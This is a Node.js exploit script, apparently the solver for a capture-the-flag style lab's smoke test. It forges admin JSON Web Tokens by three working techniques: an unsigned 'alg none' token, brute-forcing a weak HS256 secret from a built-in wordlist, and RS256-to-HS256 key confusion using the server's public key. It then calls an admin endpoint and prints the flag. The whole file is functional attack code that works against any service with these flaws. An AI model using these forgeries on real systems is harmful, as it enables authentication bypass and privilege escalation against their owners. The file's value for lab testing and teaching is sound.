// Exploit helper for the lab-19 smoke test (runs on the HOST with node's crypto + fetch — it is not
// shipped in the container). Forges an admin JWT with a chosen technique, hits /api/admin/flag with
// it, and prints the flag if it worked. Usage: node forge.mjs <technique> <base_url>
//   technique: none | crack | confusion
import crypto from 'crypto';

const [, , technique, base] = process.argv;
const b64 = (o) => Buffer.from(JSON.stringify(o)).toString('base64url');
const hmac = (input, secret) => crypto.createHmac('sha256', secret).update(input).digest('base64url');
const now = Math.floor(Date.now() / 1000);
const adminClaims = { sub: 'demo', role: 'admin', iat: now, exp: now + 3600 };

async function loginToken() {
  const r = await fetch(`${base}/api/login`, {
    method: 'POST', headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ username: 'demo', password: 'demo123' }),
  });
  return (await r.json()).token || '';
}
function forgeNone() {
  const input = `${b64({ alg: 'none', typ: 'JWT' })}.${b64(adminClaims)}`;
  return `${input}.`;
}
function forgeHS(secret) {
  const input = `${b64({ alg: 'HS256', typ: 'JWT' })}.${b64(adminClaims)}`;
  return `${input}.${hmac(input, secret)}`;
}
// Crack the HS256 secret of a token against a small wordlist (JWT cracking, hashcat mode 16500).
function crackSecret(token) {
  const [h, p, s] = token.split('.');
  if (!s) return null;
  const input = `${h}.${p}`;
  const words = ['secret', 'password', 'changeme', 'admin', 'key', 'jwt', 's3cr3t', 'secret123',
    'password123', 'letmein', 'root', 'test', '123456', 'qwerty', 'keyhole', 'jwtsecret'];
  for (const w of words) if (hmac(input, w) === s) return w;
  return null;
}

async function forgedToken() {
  if (technique === 'none') return forgeNone();
  if (technique === 'crack') {
    const sec = crackSecret(await loginToken());
    return forgeHS(sec || 'not-cracked'); // if it isn't an HS256/weak token, this will be rejected
  }
  if (technique === 'confusion') {
    const pem = await (await fetch(`${base}/api/pubkey`)).text();
    return forgeHS(pem); // sign HS256 using the RSA public key as the HMAC secret
  }
  return forgeNone();
}

const token = await forgedToken();
const r = await fetch(`${base}/api/admin/flag`, { headers: { Authorization: `Bearer ${token}` } });
const j = await r.json().catch(() => ({}));
if (j.ok && j.flag) process.stdout.write(String(j.flag));
